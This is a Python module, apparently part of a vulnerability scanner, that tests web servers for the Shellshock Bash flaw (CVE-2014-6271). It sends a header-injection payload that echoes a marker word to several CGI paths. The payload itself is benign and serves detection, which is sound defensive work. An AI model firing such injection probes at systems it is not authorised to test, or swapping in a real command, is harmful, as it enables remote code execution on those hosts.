"""
Shellshock (CVE-2014-6271) vulnerability check
Tests for Bash code injection via HTTP headers
"""

import asyncio
import aiohttp


async def run(ip: str, open_ports: list, config) -> dict:
    """Check for Shellshock vulnerability"""
    
    http_ports = [p['port'] for p in open_ports if p.get('service') in ['http', 'https']]
    
    if not http_ports:
        return None
    
    results = {}
    
    # Shellshock test payload
    payload = "() { :; }; echo; echo vulnerable"
    
    for port in http_ports:
        try:
            protocol = 'https' if port == 443 else 'http'
            url = f"{protocol}://{ip}:{port}/cgi-bin/test"
            
            # Test various CGI paths
            test_paths = [
                '/cgi-bin/test',
                '/cgi-bin/status',
                '/cgi-bin/admin',
                '/cgi-sys/test.cgi',
                '/test.cgi'
            ]
            
            vulnerable = False
            
            async with aiohttp.ClientSession() as session:
                for path in test_paths:
                    url = f"{protocol}://{ip}:{port}{path}"
                    
                    headers = {
                        'User-Agent': payload,
                        'Referer': payload,
                        'Cookie': payload
                    }
                    
                    try:
                        async with session.get(
                            url,
                            headers=headers,
                            timeout=aiohttp.ClientTimeout(total=5),
                            ssl=False
                        ) as response:
                            text = await response.text()
                            
                            if 'vulnerable' in text:
                                vulnerable = True
                                results[port] = {
                                    'vulnerable': True,
                                    'cve': 'CVE-2014-6271',
                                    'severity': 'CRITICAL',
                                    'path': path,
                                    'description': 'Shellshock vulnerability detected'
                                }
                                break
                    except:
                        continue
            
            if not vulnerable and port not in results:
                results[port] = {
                    'vulnerable': False,
                    'note': 'No CGI endpoints found or not vulnerable'
                }
                
        except Exception as e:
            if config.verbose > 2:
                print(f"        Shellshock check error for port {port}: {e}")
    
    return results if results else None
